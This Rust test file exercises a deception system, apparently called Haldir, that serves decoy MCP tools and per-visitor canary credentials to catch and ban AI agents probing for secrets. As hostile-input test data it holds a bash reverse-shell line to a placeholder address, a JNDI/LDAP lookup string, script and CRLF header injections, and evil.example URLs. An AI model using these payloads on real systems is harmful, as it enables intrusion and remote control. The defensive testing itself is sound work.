//! The MCP server of several nodes, seen by an agent that has read the source of Haldir and compares them.

mod suspect_support;

use std::collections::{BTreeMap, BTreeSet};
use std::time::Duration;

use haldir_core::decoys::api_root;
use haldir_core::{ActorKey, BlockedAiSink, DeploymentMode, EnforcementAction, HaldirConfig, Moment, ReaderKeys, reader_key_ids};
use haldir_enforce::BanVerdict;
use haldir_storage::{SavedEvent, SqliteStore};
use serde_json::{Value, json};
use suspect_support::*;
use tempfile::TempDir;

/// The tools in the order of the list.
const EXPORT: usize = 0;
const OVERRIDE: usize = 1;
const QUERY: usize = 2;
const ROLES: usize = 3;
const SECRET: usize = 4;
/// What every node called them up to 0.3.18.
const OLD_TOOLS: [&str; 5] = ["dump_production_secrets", "override_auth_policy", "query_internal_db", "describe_cloud_iam", "read_secret_vault"];
const OLD_RESOURCES: [&str; 3] = ["config://prod/database.env", "k8s://default/secrets/edge-tls", "audit://internal/tokens.json"];

/// What the real programs and protocols say too.
const REAL: [(&str, &[&str]); 7] = [
    ("the protocol", &["protocolVersion", "serverInfo", "listChanged", "inputSchema", "mimeType", "text/plain", "application/json", "application/yaml", "Method not found"]),
    ("the SDKs in Python and TypeScript", &["Unknown tool: ", "MCP error -0: Tool ", "Unknown resource: ", "MCP error -0: Resource ", "Unknown prompt: ", "MCP error -0: Prompt "]),
    ("PostgreSQL and MySQL", &["does not exist", "Table '"]),
    ("the API of AWS", &["RoleName", "RoleId", "CreateDate", "AttachedPolicies", "PolicyName", "PolicyArn", "AccessKey", "UserName", "arn:aws:", "MaxSessionDuration", "Description", "An error occurred (NoSuchEntity)", "Amazon"]),
    ("the API of Vault", &["request_id", "lease_id", "lease_duration", "wrap_info", "created_time", "deletion_time", "custom_metadata", "No value found at"]),
    ("Kubernetes", &["apiVersion: v0", "kind: Secret", "metadata:", "annotations:", "namespace: ", "type: Opaque", "stringData:"]),
    ("the frameworks and tools that read these names", &["AWS_", "DATABASE_URL", "REDIS_URL", "access_key_id", "secret_access_key", "created_at", "client_id"]),
];

fn is_real(_: &str, phrase: &str) -> bool { REAL.iter().any(|(_, known)| known.iter().any(|known| phrase.contains(known))) }

/// An agent with one session.
struct Agent<'a> { node: &'a Node, client: &'a reqwest::Client, visitor: u8, session: String }

impl<'a> Agent<'a> {
    async fn new(node: &'a Node, client: &'a reqwest::Client, visitor: u8) -> Self {
        let mut agent = Self { node, client, visitor, session: String::new() };
        let hello = agent.post(&json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})).await;
        agent.session = hello.headers["mcp-session-id"].to_str().expect("session id").to_owned();
        agent
    }

    async fn post(&self, body: &Value) -> Seen {
        let request = self.client.post(format!("http://{}/mcp", self.node.site)).header("X-Forwarded-For", format!("198.51.100.{}", self.visitor));
        let request = if self.session.is_empty() { request } else { request.header("mcp-session-id", &self.session) };
        send(request.json(body)).await
    }

    async fn ask(&self, method: &str, params: Value) -> Value {
        let answer = self.post(&json!({"jsonrpc": "2.0", "id": 7, "method": method, "params": params})).await;
        assert_eq!(answer.status, 200, "{method}: {}", answer.body);
        serde_json::from_str(&answer.body).unwrap_or_else(|e| panic!("{method}: {e}: {}", answer.body))
    }

    async fn tools(&self) -> Vec<Value> { self.ask("tools/list", json!({})).await["result"]["tools"].as_array().expect("tools").clone() }

    async fn tool(&self, at: usize) -> String { self.tools().await[at]["name"].as_str().expect("name").to_owned() }

    async fn call_named(&self, name: &str, arguments: Value) -> (String, bool) {
        let result = self.ask("tools/call", json!({"name": name, "arguments": arguments})).await["result"].clone();
        (result["content"][0]["text"].as_str().unwrap_or_else(|| panic!("no text: {result}")).to_owned(), result["isError"] == true)
    }

    async fn call(&self, at: usize, arguments: Value) -> (String, bool) { self.call_named(&self.tool(at).await, arguments).await }

    /// The answer of a call that worked.
    async fn works(&self, at: usize, arguments: Value) -> String {
        let (text, is_error) = self.call(at, arguments.clone()).await;
        assert!(!is_error, "{arguments}: {text}");
        text
    }

    async fn fails(&self, at: usize, arguments: Value) -> String {
        let (text, is_error) = self.call(at, arguments.clone()).await;
        assert!(is_error, "{arguments}: {text}");
        text
    }

    async fn uris(&self) -> Vec<String> {
        let list = self.ask("resources/list", json!({})).await;
        list["result"]["resources"].as_array().expect("resources").iter().map(|one| one["uri"].as_str().expect("uri").to_owned()).collect()
    }

    async fn read(&self, uri: &str) -> Value { self.ask("resources/read", json!({"uri": uri})).await }

    /// The values that the schema of a tool names for its first argument.
    async fn values(&self, at: usize) -> Vec<String> {
        let tool = self.tools().await[at].clone();
        let Some(text) = tool["inputSchema"]["properties"].as_object().expect("properties").values().find_map(|p| p["description"].as_str().map(str::to_owned)) else { return Vec::new() };
        text.trim_matches(['(', ')']).split(", ").filter_map(|value| value.split(' ').next_back()).map(str::to_owned).collect()
    }

    fn keys(&self) -> ReaderKeys { ReaderKeys::of(&self.engine(), &self.node.secret, [198, 51, 100, self.visitor].into()) }

    fn engine(&self) -> haldir_core::CanaryEngine {
        let mut engine = (*self.node.engine).clone();
        engine.set_aws_account(self.node.company.account);
        engine
    }
}

/// Every string in an answer, and the names of its members.
fn texts(value: &Value) -> Vec<String> {
    match value {
        Value::String(text) => vec![text.clone()],
        Value::Array(all) => all.iter().flat_map(texts).collect(),
        Value::Object(all) => all.iter().flat_map(|(name, value)| [vec![name.clone()], texts(value)].concat()).collect(),
        _ => Vec::new(),
    }
}

#[tokio::test]
async fn no_two_nodes_say_the_same() {
    let (app, client) = (serve_app().await, client());
    let nodes = nodes(DeploymentMode::Standalone, app, |_| ()).await;
    let mut seen: BTreeMap<String, Vec<BTreeSet<String>>> = BTreeMap::new();
    let mut names: BTreeMap<String, usize> = BTreeMap::new();
    let now = Moment::at(now_ms() / 1_000 + 5);
    for node in &nodes {
        let agent = Agent::new(node, &client, 20).await;
        let mut said: Vec<(String, String)> = Vec::new();
        for method in ["initialize", "tools/list", "resources/list", "prompts/list", "logging/setLevel"] {
            said.push((method.to_owned(), texts(&agent.ask(method, json!({})).await).join("\n")));
        }
        for (at, tool) in agent.tools().await.iter().enumerate() {
            let name = tool["name"].as_str().expect("name");
            assert!(name.len() <= 64 && name.bytes().all(|b| b.is_ascii_alphanumeric() || b"_-".contains(&b)), "{name}");
            assert!(!OLD_TOOLS.contains(&name), "{name}");
            *names.entry(name.to_owned()).or_default() += 1;
            said.push((format!("tool {at}"), agent.works(at, json!({})).await));
            if at != OVERRIDE {
                said.push((format!("tool {at} refuses"), agent.fails(at, json!({"table": "nothing_here", "role_name": "nothing_here", "secret_path": "nothing_here", "environment": "nothing_here"})).await));
            }
        }
        said.push(("no such tool".to_owned(), agent.call_named("no_such_tool", json!({})).await.0));
        for (at, uri) in agent.uris().await.iter().enumerate() {
            assert!(!OLD_RESOURCES.contains(&uri.as_str()), "{uri}");
            said.push((format!("resource {at}"), texts(&agent.read(uri).await["result"]).join("\n")));
        }
        let prompts = agent.ask("prompts/list", json!({})).await["result"]["prompts"].as_array().expect("prompts").clone();
        for (at, prompt) in prompts.iter().enumerate() {
            said.push((format!("prompt {at}"), texts(&agent.ask("prompts/get", json!({"name": prompt["name"]})).await["result"]).join("\n")));
        }
        for (method, params) in [("resources/read", json!({"uri": "file:///nothing"})), ("prompts/get", json!({"name": "nothing"}))] {
            let answer = agent.ask(method, params).await;
            assert_eq!(answer["error"]["code"], -32602, "{answer}");
            said.push((format!("{method} refuses"), answer["error"]["message"].as_str().expect("message").to_owned()));
        }
        for (surface, text) in &said {
            for at in 0..text.len().saturating_sub(18) {
                let Some(date) = text.get(at..at + 19).filter(|d| d.as_bytes()[4] == b'-' && d.as_bytes()[7] == b'-' && d.as_bytes()[13] == b':' && d.starts_with("20")) else { continue };
                assert!(date.replace('T', " ") <= now.sql(), "{surface} says {date}");
            }
        }
        for (surface, text) in said { seen.entry(surface).or_default().push(node.phrases(&text)); }
    }
    let alike = alike(&seen, is_real);
    assert!(alike.is_empty(), "\n{alike}");
    let common: Vec<_> = names.iter().filter(|(_, on)| **on > NODES / 2).collect();
    assert!(common.is_empty(), "{common:?}");
}

#[tokio::test]
async fn arguments_change_the_answer() {
    let (app, client) = (serve_app().await, client());
    for node in &nodes(DeploymentMode::Standalone, app, |_| ()).await {
        let agent = Agent::new(node, &client, 21).await;
        let tables = agent.values(QUERY).await;
        assert!(tables.len() >= 3, "{tables:?}");
        let mut answers = BTreeSet::new();
        for table in &tables {
            let answer = agent.works(QUERY, json!({"table": table})).await;
            assert!(answer.contains(table.as_str()), "{table}: {answer}");
            answers.insert(answer);
            let rows = |text: &str| serde_json::from_str::<Value>(text).expect("json")["rows"].as_array().expect("rows").len();
            assert_eq!(rows(&agent.works(QUERY, json!({"table": table, "limit": 1})).await), 1, "{table}");
            assert!(rows(&agent.works(QUERY, json!({"table": table, "limit": 4_000_000_000u64})).await) <= 50, "{table}");
        }
        assert_eq!(answers.len(), tables.len());
        assert!(agent.fails(QUERY, json!({"table": "wp_options"})).await.contains("wp_options"));

        for (tool, name) in [(ROLES, "role_name"), (SECRET, "secret_path"), (EXPORT, "environment")] {
            let known = agent.values(tool).await;
            assert!(known.len() >= 2, "{name}: {known:?}");
            let mut answers = BTreeSet::new();
            for value in &known {
                let answer = agent.works(tool, json!({name: value})).await;
                if tool == ROLES { assert!(answer.contains(value.as_str()), "{value}: {answer}"); }
                answers.insert(answer);
            }
            assert_eq!(answers.len(), known.len(), "{name}");
            assert!(agent.fails(tool, json!({name: "never-heard-of"})).await.contains("never-heard-of"), "{name}");
        }
        let old = agent.works(SECRET, json!({"revision": 1})).await;
        assert!(!old.contains(&agent.keys().bearer), "an old version has the key of today: {old}");
        assert!(agent.fails(SECRET, json!({"revision": 4_000})).await.contains("No value found"));
        let opened = agent.works(OVERRIDE, json!({"ticket_id": "OPS-7731", "scope": "edge-cache"})).await;
        assert!(opened.contains("OPS-7731") && opened.contains("edge-cache"), "{opened}");

        for hostile in ["bash -i >& /dev/tcp/192.0.2.1/4444 0>&1".to_owned(), "https://evil.example/x".to_owned(), "\u{202e}<script>".to_owned(), "x".repeat(12_000)] {
            for tool in [EXPORT, OVERRIDE, QUERY, ROLES, SECRET] {
                let (text, is_error) = agent.call(tool, json!({"table": hostile, "role_name": hostile, "secret_path": hostile, "environment": hostile, "ticket_id": hostile})).await;
                assert!(is_error && text.len() < 400 && !text.contains("evil.example") && !text.contains("<script>") && !text.contains("/dev/tcp"), "{text}");
            }
        }
        // Neither the numbers nor the shapes of an argument stop an answer.
        for odd in [json!({"table": 5}), json!({"limit": "2"}), json!({"limit": -3}), json!({"limit": 1.5}), json!([1]), json!("x"), Value::Null] {
            assert!(!agent.call(QUERY, odd).await.0.is_empty());
        }
    }
}

#[tokio::test]
async fn each_visitor_has_keys_of_their_own() {
    let (app, client) = (serve_app().await, client());
    let node = node(3, DeploymentMode::Standalone, app, |_| ()).await;
    let mut taken = Vec::new();
    for visitor in [31, 32, 31] {
        let agent = Agent::new(&node, &client, visitor).await;
        let mut all = String::new();
        for tool in [EXPORT, OVERRIDE, QUERY, ROLES, SECRET] { all.push_str(&agent.works(tool, json!({})).await); }
        for uri in agent.uris().await { all.push_str(&texts(&agent.read(&uri).await).join("\n")); }
        let keys = agent.keys();
        for key in [&keys.aws_key_id, &keys.aws_secret, &keys.bearer, &keys.api_key] { assert!(all.contains(key.as_str()), "{key} is not in {all}"); }
        taken.push((keys, all));
    }
    assert_ne!(taken[0].0, taken[1].0);
    assert_eq!(taken[0].0, taken[2].0);
    assert!(!taken[0].1.contains(&taken[1].0.bearer) && !taken[1].1.contains(&taken[0].0.bearer));

    let [aws, bearer, _] = reader_key_ids(&node.secret, [198, 51, 100, 31].into());
    let engine = Agent::new(&node, &client, 31).await.engine();
    let sigv4 = format!("AWS4-HMAC-SHA256 Credential={}/20261230/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=00", taken[0].0.aws_key_id);
    for (value, id) in [(sigv4, aws), (format!("Bearer {}", taken[0].0.bearer), bearer)] {
        let found = engine.scan_http_headers_and_uri_iter("/", None, [("authorization", value.as_str())]).expect("known");
        assert_eq!(found.canary_id, id);
    }

    // The path in the answers is one that only decoys name.
    let from = &taken[0].1[taken[0].1.find(&api_root(&node.company)).expect("a path of the internal API")..];
    let path = &from[..from.find(['"', '\n', ' ']).expect("its end")];
    send(node.get(&client, 33, path)).await;
    assert!(node.bans.check(&ActorKey::Ip([198, 51, 100, 33].into()), None, now_ms()) != BanVerdict::Allow, "{path}");
}

async fn saved(store: &SqliteStore, wanted: usize) -> Vec<SavedEvent> {
    for _ in 0..100 {
        let events = store.load_events_async(None, 0, 100).await.expect("events").events;
        if events.len() >= wanted { return events; }
        tokio::time::sleep(Duration::from_millis(30)).await;
    }
    panic!("fewer than {wanted} events")
}

type Adjust = fn(&mut HaldirConfig);

#[tokio::test]
async fn an_event_names_the_keys_that_were_shown() {
    let (app, client) = (serve_app().await, client());
    let ways: [(&str, Adjust); 3] = [
        ("shadow mode", |policy| policy.shadow_mode = true),
        ("allowlist", |policy| policy.allowlist_cidrs = vec!["198.51.100.0/24".parse().expect("cidr")]),
        ("drop", |policy| policy.blocked_ai_sink = BlockedAiSink::Drop),
    ];
    for (way, adjust) in ways {
        let dir = TempDir::new().expect("tempdir");
        let store = SqliteStore::open(&dir.path().join("haldir.db")).expect("open");
        let node = node_with(4, DeploymentMode::Standalone, app, Some(store.clone()), adjust).await;
        // Another visitor for each call, because the first one may bring a ban.
        let ids = |visitor: u8| reader_key_ids(&node.secret, [198, 51, 100, visitor].into());
        let agent = Agent::new(&node, &client, 41).await;
        let role = agent.works(ROLES, json!({})).await;
        assert!(role.contains(&agent.keys().aws_key_id) && !role.contains(&agent.keys().bearer), "{role}");
        let agent = Agent::new(&node, &client, 42).await;
        agent.fails(ROLES, json!({"role_name": "nobody"})).await;
        let agent = Agent::new(&node, &client, 43).await;
        let (_, is_error) = agent.call_named(OLD_TOOLS[2], json!({})).await;
        assert!(is_error);
        let agent = Agent::new(&node, &client, 44).await;
        let uri = agent.uris().await[1].clone();
        assert!(texts(&agent.read(&uri).await).join("\n").contains(&agent.keys().bearer));

        let events = saved(&store, 4).await;
        let of = |visitor: u8| {
            let actor = ActorKey::Ip([198, 51, 100, visitor].into());
            let event = events.iter().find(|event| event.record.actor.ip() == actor.ip()).unwrap_or_else(|| panic!("{way}: nothing of {visitor} in {events:#?}"));
            event.given_keys.clone()
        };
        assert_eq!(of(41), [ids(41)[0]], "{way}: the role");
        assert!(of(42).is_empty(), "{way}: a role that is not there");
        assert!(of(43).is_empty(), "{way}: a tool that is not there");
        assert_eq!(of(44), [ids(44)[1]], "{way}: the resource");
        assert_eq!(events.len(), 4, "{way}: one event for each call");
    }
}

/// In the tarpit every decoy holds the keys of its reader, also those that the answer did not show.
#[tokio::test]
async fn whoever_comes_into_the_tarpit_finds_all_keys() {
    let (app, client) = (serve_app().await, client());
    let dir = TempDir::new().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("haldir.db")).expect("open");
    let node = node_with(4, DeploymentMode::Standalone, app, Some(store.clone()), |_| ()).await;
    Agent::new(&node, &client, 51).await.works(ROLES, json!({})).await;
    let event = saved(&store, 1).await.remove(0);
    assert!(matches!(event.record.action, Some(EnforcementAction::TarpitIp { .. })), "{event:?}");
    let given: BTreeSet<[u8; 8]> = event.given_keys.iter().map(|id| id.0).collect();
    assert_eq!(given, reader_key_ids(&node.secret, [198, 51, 100, 51].into()).iter().map(|id| id.0).collect());
}

/// Only who has read an older source knows these names. They get what the server says to any wrong name, and are caught.
#[tokio::test]
async fn the_names_of_older_versions_still_trip() {
    let (app, client) = (serve_app().await, client());
    let node = node(5, DeploymentMode::Standalone, app, |_| ()).await;
    let banned = |visitor: u8| node.bans.check(&ActorKey::Ip([198, 51, 100, visitor].into()), None, now_ms()) != BanVerdict::Allow;
    for (at, name) in OLD_TOOLS.iter().enumerate() {
        let agent = Agent::new(&node, &client, 60 + at as u8).await;
        let (old, never) = (agent.call_named(name, json!({})).await, agent.call_named("x", json!({})).await);
        assert_eq!(old.0.replace(name, "x"), never.0);
        assert!(old.1 && banned(agent.visitor), "{name}");
    }
    for (at, uri) in OLD_RESOURCES.iter().enumerate() {
        let agent = Agent::new(&node, &client, 70 + at as u8).await;
        assert_eq!(agent.read(uri).await["error"]["code"], -32602);
        assert!(banned(agent.visitor), "{uri}");
    }
    let agent = Agent::new(&node, &client, 80).await;
    agent.call_named("x", json!({})).await;
    agent.read("file:///x").await;
    assert!(!banned(80), "a wrong name is no trap");
}

#[tokio::test]
async fn a_refusal_has_no_text_and_sessions_have_new_names() {
    let (app, client) = (serve_app().await, client());
    let nodes = nodes(DeploymentMode::Standalone, app, |_| ()).await;
    let mut shapes = BTreeSet::new();
    for node in &nodes {
        for request in [client.post(format!("http://{}/mcp", node.site)).body("{"), client.post(format!("http://{}/messages?sessionId=a%20b", node.site)).body("{}"), client.post(format!("http://{}/messages?sessionId=ab", node.site)).body("{")] {
            let answer = send(request.header("X-Forwarded-For", "198.51.100.90")).await;
            assert_eq!((answer.status, answer.body.as_str()), (400, ""));
        }
        let (one, two) = (Agent::new(node, &client, 90).await.session, Agent::new(node, &client, 90).await.session);
        assert_ne!(one, two);
        assert!(!one.starts_with("mcp-"), "{one}");
        shapes.insert(one.chars().map(|c| if c == '-' { '-' } else { 'x' }).collect::<String>());
    }
    assert!(shapes.len() > 1, "{shapes:?}");
}

/// What the name of a tool says comes back neither in the answer nor in its headers, and is no trap.
#[tokio::test]
async fn hostile_names_of_tools_do_not_come_back() {
    let (app, client) = (serve_app().await, client());
    for number in 5..9 {
        let node = node(number, DeploymentMode::Standalone, app, |_| ()).await;
        let agent = Agent::new(&node, &client, 81).await;
        for name in ["<script>alert(1)</script>", "https://evil.example/x", "javascript:alert(1)", "a\r\nX-Evil: 1", "${jndi:ldap://evil.example/a}", &"a".repeat(5_000)] {
            let answer = agent.post(&json!({"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": name, "arguments": {}}})).await;
            assert_eq!(answer.status, 200, "{name}");
            let result: Value = serde_json::from_str(&answer.body).expect("json");
            assert_eq!(result["result"]["isError"], true, "{name}: {}", answer.body);
            assert!(!answer.body.contains("evil") && !answer.body.contains("script") && answer.body.len() < 300, "{name}: {}", answer.body);
            assert!(!answer.headers.contains_key("x-evil"), "{name}");
        }
        assert!(node.bans.check(&ActorKey::Ip([198, 51, 100, 81].into()), None, now_ms()) == BanVerdict::Allow, "a wrong name is no trap");
    }
}
